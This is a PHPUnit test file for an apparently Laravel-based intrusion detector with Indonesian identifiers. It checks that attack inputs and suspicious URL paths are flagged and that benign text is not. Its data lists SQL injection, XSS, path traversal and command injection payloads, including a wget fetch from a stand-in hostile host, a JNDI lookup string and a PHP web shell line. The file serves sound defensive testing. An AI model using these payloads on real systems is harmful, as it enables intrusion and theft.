<?php

namespace Threatwatch\Tests;

use Illuminate\Http\Request;
use Illuminate\Http\UploadedFile;
use PHPUnit\Framework\Attributes\DataProvider;
use Threatwatch\Detektor;

class DetektorTest extends TestCase
{
  public static function serangan(): array
  {
    return self::beriNama([
      ['sqli', "Uji' OR '1'='1"], ['sqli', "Uji' AND '1'='2"], ['sqli', "1' AND 1=1--"],
      ['sqli', '1 UNION SELECT username, password FROM users'], ['sqli', '1/**/union/**/all/**/select/**/1,2,3'], ['sqli', '-1 UNION ALL SELECT NULL,NULL#'],
      ['sqli', "1' AND SLEEP(5)-- -"], ['sqli', "1); WAITFOR DELAY '0:0:5'--"], ['sqli', "x'; DROP TABLE users;--"], ['sqli', "admin'--"], ['sqli', "admin' #"],
      ['sqli', '1 AND extractvalue(1,concat(0x7e,version()))'], ['sqli', "' or ''='"], ['sqli', '") or ("a"="a'], ['sqli', "1' ORDER BY 10--"],
      ['sqli', '1%2527%2520OR%25201%253D1'], ['sqli', '(select(0)from(select(sleep(15)))v)'],
      ['xss', '<script>alert(1)</script>'], ['xss', '"><img src=x onerror=alert(1)>'], ['xss', '<svg/onload=confirm(1)>'], ['xss', 'javascript:alert(document.domain)'],
      ['xss', '&lt;script&gt;alert(1)&lt;/script&gt;'], ['xss', '%3Cscript%3Ealert(1)%3C/script%3E'], ['xss', '<iframe src=//jahat.example>'], ['xss', "<a href=x onmouseover='alert(1)'>"],
      ['lfi', '../../../../etc/passwd'], ['lfi', '..%2f..%2f..%2fetc%2fpasswd'], ['lfi', 'php://filter/convert.base64-encode/resource=index'], ['lfi', '/proc/self/environ'],
      ['rce', '; cat /etc/issue'], ['rce', '| wget http://jahat.example/x.sh'], ['rce', '$(whoami)'], ['rce', '`id`'], ['rce', '${jndi:ldap://jahat.example/a}'],
      ['rce', '<?php system($_GET["c"]); ?>'], ['rce', "eval(base64_decode('aaaa'))"], ['rce', '{{7*7}}'],
    ]);
  }

  public static function teksBiasa(): array
  {
    return self::beriNama([
      ["O'Brien"], ["'satu' dan \"dua\""], ["Jum'at, 25 Desember"], ["Ma'ruf & Nur'aini"], ['Kecamatan Kadia/Wua-Wua; RT 01 = RW 02'],
      ['Mohon info PBB 2026 = berapa? Saya bayar 1 atau 2 kali'], ['Saya tidur (sleep (8 hours)) lalu bangun'], ['Permohonan lewat system (PPID) online'],
      ['Harga; cat tembok 5 kg, cat kayu 2 kg'], ['Bahasa: JavaScript: The Good Parts'], ['Pilih dari daftar: union, select, atau join'], ['Please select all options from the list'],
      ['Email: budi@contoh.go.id; telp 0401-312345'], ['Rp 1.000.000,- (satu juta rupiah)'], ['a < b dan b > c, jadi a < c'], ['Nilai x<5 atau y>10'], ['Jalan "Ahmad Yani" no. 5 or 6'],
      ["Program 'Kota Bersih' and 'Smart City'"], ['5 or 6 orang, 10 and 20'], ['Drop box di kantor; insert dokumen ke map'], ['Baris satu -- baris dua'], ["Tanda kutip tunggal di akhir'"],
      ['Kami order by phone 2 kali'], ['C# dan F# #kota'], ["Toko 'Maju' #1 di kota"], ['https://contoh.go.id/berita/apbd-2026?hal=2&urut=baru#isi'], ['50% diskon, 100%'],
      ["Bagaimana cara 'mengurus' KTP?\n-- Terima kasih"], ['Surat No. 045.2/1234/2026 || Tembusan'], ['Lihat ../lampiran.pdf'], ['Sistem {{ nama }} pada template'], ['It\'s 5 or 6; I\'d like "both"'],
      ['Saya menjual "A" or "B"'], ['Ibu Hj. Sitti Nur\'ain, S.Pd., M.Si. (Kepala Dinas) = PPK'], ["Apakah '1' atau '2' = benar"], ['http://localhost/data?x=1&y=2'], ['onclick = tombol ditekan'],
    ]);
  }

  #[DataProvider('serangan')]
  public function test_pola_serangan_dikenali(string $aturan, string $teks): void
  {
    $this->assertSame($aturan, app(Detektor::class)->teks($teks)?->kunci);
  }

  #[DataProvider('teksBiasa')]
  public function test_teks_biasa_tidak_dianggap_serangan(string $teks): void
  {
    $temuan = app(Detektor::class)->teks($teks);
    $this->assertNull($temuan, "Salah deteksi {$temuan?->kunci}: {$temuan?->cuplikan}");
  }

  public static function alamatMencurigakan(): array
  {
    return self::beriNama([
      ['rahasia', '/.env', false], ['rahasia', '/.git/config', false], ['rahasia', '/app/.env.production', false], ['rahasia', '/%2eenv', false],
      ['rahasia', '/composer.json', true], ['rahasia', '/phpmyadmin/index.php', true], ['rahasia', '/phpinfo.php', true], ['rahasia', '/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php', true],
      ['wordpress', '/wp-login.php', true], ['wordpress', '/blog/wp-content/plugins/x/readme.txt', true], ['wordpress', '/xmlrpc.php', true],
      ['wordpress', '/wp-content/uploads/', true], ['wordpress', '/wp-content/plugins/x/gambar.jpg', true], ['wordpress', '/wp-content/uploads/2019/07/x.php', true], ['cadangan', '/uploads/db.sql', true],
      ['webshell', '/cache.php', true], ['webshell', '/images/shell.phtml', true], ['webshell', '/about.PHP', true], ['webshell', '/index.php.php', true],
      ['wordpress', '/WordPress', true], ['wordpress', '/wp/', true], ['wordpress', '/wp-old', true], ['cadangan', '/OLD', true], ['cadangan', '/backup/', true], ['cadangan', '/oldsite', true],
      ['rahasia', '/storage/logs/laravel.log', true], ['rahasia', '/docker-compose.yml', true], ['rahasia', '/vendor/ignition/health-check', true], ['rahasia', '/_debugbar/open?op=get&id=X', true],
      ['aplikasi', '/administrator/components/com_fabrik/fabrik.xml', true], ['aplikasi', '/core/CHANGELOG.txt', true], ['aplikasi', '/login.action', true], ['aplikasi', '/app/kibana', true],
      ['aplikasi', '/Telerik.Web.UI.WebResource.axd?type=rau', true], ['aplikasi', '/manager/html', true], ['rce', '/login?--env=local', false], ['rce', '/?%2D%2Denv=production&a=1', false],
      ['cadangan', '/backup.zip', true], ['cadangan', '/db.sql', true], ['cadangan', '/site-2026.tar.gz', true], ['cadangan', '/dump.sql.gz', true],
      ['lfi', '/unduh/..%2f..%2f..%2fetc/passwd', false], ['xss', '/cari/<script>alert(1)</script>', false],
      ['rahasia', '/config.json', true], ['rahasia', '/config.js', true],
      ['aplikasi', '/components/com_jce/editor/extensions/search/link.xml', true], ['aplikasi', '/modules/mod_unggah/mod_unggah.xml', true], ['aplikasi', '/media/mod_unggah/css/styles.css', true],
      ['aplikasi', '/media/editors/jce/jce.min.js', true], ['aplikasi', '/plugins/system/helix3/helix3.xml', true], ['aplikasi', '/_fragment?_path=x&_hash=y', true],
      ['cadangan', '/cgi-bin.gz', true], ['cadangan', '/.well-known.rar', true], ['cadangan', '/app.tar.gz', true], ['cadangan', '/application.zip', true],
      ['cadangan', 'https://www.contoh.go.id/contoh.go.id.tar.gz', true], ['cadangan', 'https://www.contoh.go.id/contoh.zip', true], ['cadangan', 'https://contoh.go.id/Contoh.go.id.rar', true],
    ]);
  }

  #[DataProvider('alamatMencurigakan')]
  public function test_alamat_mencurigakan(string $aturan, string $alamat, bool $bilaTidakAda): void
  {
    $temuan = app(Detektor::class)->alamat($this->minta($alamat));

    $this->assertSame([$aturan, $bilaTidakAda], [$temuan?->kunci, $temuan?->bilaTidakAda]);
  }

  public static function alamatBiasa(): array
  {
    return self::beriNama([
      ['/'], ['/berita/pemkot-raih-wtp-2026'], ['/index.php'], ['/index.php/berita'], ['/.well-known/security.txt'], ['/robots.txt'], ['/sitemap.xml'],
      ['/ppid/dokumen/lkpj-2025.pdf'], ['/unduh/data-penduduk-2026.zip'], ['/unduh/formulir.zip'], ['/wp-content/uploads/2019/07/WhatsApp-Image-2019-07-01-at-10.20.30.jpeg'], ['/wp-content/uploads/2020/01/Formulir%20KTP.pdf'], ['/environment'], ['/admin/masuk'], ['/cari?q=Jum%27at+Agung&hal=2'],
      ['/livewire/livewire.min.js?id=abc'], ['/build/assets/app-Bx1.js'], ['/opd/dinas-php'], ['/cari?q=wp-login.php'], ['/konfigurasi'], ['/data/sql-server'], ['/webapp'],
      ['/horizon/api/stats'], ['/autodiscover/autodiscover.xml'], ['/geoserver/wms?layers=batas'], ['/components/com_content/foto.jpg'], ['/administrator'], ['/2024'], ['/blog'], ['/berita/new'], ['/old-town'],
      ['/backup-data-center'], ['/testimoni'], ['/demografi'], ['/dokumen/login'], ['/pindah-dari-wordpress'], ['/katalog'], ['/cari?q=--env=local'], ['/cari?q=laravel+--env'],
      ['/ppid?urut=tahun&arah=desc&kategori[]=1&kategori[]=2'], ['/verifikasi/10/abc?expires=1767&signature=a1--'], ['/cari?utm_source=fb&fbclid=IwAR0_--x'],
      ['/api/config.json'], ['/peta/config.js'], ['/geoserver/wfs?service=WFS'], ['/modules/mod_galeri/foto.png'], ['/media/com_galeri/2019/pawai.JPG'], ['/components/com_unduhan/berkas/surat-edaran.pdf'], ['/media/com_unduhan/formulir.docx'], ['/media/berita.xml'], ['/plugins/system.xml'],
      ['/formulir.zip'], ['/penduduk-2026.rar'], ['https://contoh.go.id/lain.go.id.zip'], ['https://contoh.go.id/unduh/contoh.zip'], ['https://contoh.go.id/contoh.go.id.pdf'], ['https://contoh.go.id/contoh-peta-2026.zip'],
    ]);
  }

  #[DataProvider('alamatBiasa')]
  public function test_alamat_biasa(string $alamat): void
  {
    $temuan = app(Detektor::class)->alamat($this->minta($alamat));
    $this->assertNull($temuan, "Salah deteksi {$temuan?->kunci}: {$temuan?->cuplikan}");
  }

  public function test_pemindai_dikenali_dari_user_agent(): void
  {
    $this->assertSame('pemindai', app(Detektor::class)->alamat($this->minta('/', 'sqlmap/1.8#stable'))?->kunci);
    $this->assertNull(app(Detektor::class)->alamat($this->minta('/', 'Mozilla/5.0 (Windows NT 10.0) Chrome/143.0 Safari/537.36')));
    $this->assertNull(app(Detektor::class)->alamat($this->minta('/', 'curl/8.5.0')));
  }

  public function test_kiriman_livewire_dan_unggahan(): void
  {
    $livewire = Request::create('/livewire/update', 'POST', server: ['CONTENT_TYPE' => 'application/json'], content: json_encode(['_token' => "x' or 1=1--", 'components' => [[
      'snapshot' => '{"data":{"isi":"<script>"}}', 'updates' => ['nama' => "Uji' OR '1'='1"], 'calls' => [],
    ]]]));
    $this->assertSame('sqli', app(Detektor::class)->kiriman($livewire)?->kunci);

    $aman = Request::create('/livewire/update', 'POST', server: ['CONTENT_TYPE' => 'application/json'], content: json_encode(['components' => [[
      'snapshot' => '{"data":{"isi":"<script>alert(1)</script>"}}', 'updates' => ['nama' => "O'Brien", 'password' => "' or 1=1--"], 'calls' => [['method' => 'kirim', 'params' => []]],
    ]]]));
    $this->assertNull(app(Detektor::class)->kiriman($aman));

    $unggah = fn (string $nama) => Request::create('/kontak', 'POST', files: ['lampiran' => UploadedFile::fake()->create($nama, 1)]);
    $this->assertSame('unggahan', app(Detektor::class)->kiriman($unggah('foto.php'))?->kunci);
    $this->assertSame('unggahan', app(Detektor::class)->kiriman($unggah('foto.phtml.jpg'))?->kunci);
    $this->assertNull(app(Detektor::class)->kiriman($unggah('ktp.budi.pdf')));
  }

  public function test_aturan_bisa_dimatikan_dan_alamat_bisa_dikecualikan(): void
  {
    config(['threatwatch.matikan_aturan' => ['xss']]);
    $this->assertNull(app(Detektor::class)->teks('<script>alert(1)</script>'));

    config(['threatwatch.kecualikan' => ['berita/*']]);
    $this->assertNull(app(Detektor::class)->alamat($this->minta("/berita/a?q=1'+OR+1=1")));
    $this->assertNotNull(app(Detektor::class)->alamat($this->minta("/cari?q=1'+OR+1=1")));
  }

  public function test_teks_panjang_tetap_cepat(): void
  {
    $mulai = hrtime(true);
    foreach ([str_repeat("a' ", 7000), str_repeat('<a ', 7000), str_repeat('../', 1) . str_repeat('( ', 9000), str_repeat('union ', 3000)] as $teks) {
      app(Detektor::class)->teks($teks);
    }
    $this->assertLessThan(500, (hrtime(true) - $mulai) / 1e6);
  }

  private function minta(string $alamat, string $agen = 'Mozilla/5.0'): Request
  {
    return Request::create($alamat, server: ['HTTP_USER_AGENT' => $agen]);
  }

  private static function beriNama(array $daftar): array
  {
    return array_combine(array_map(fn ($d) => mb_strimwidth(implode(' ', array_map(strval(...), $d)), 0, 70), $daftar), $daftar);
  }
}
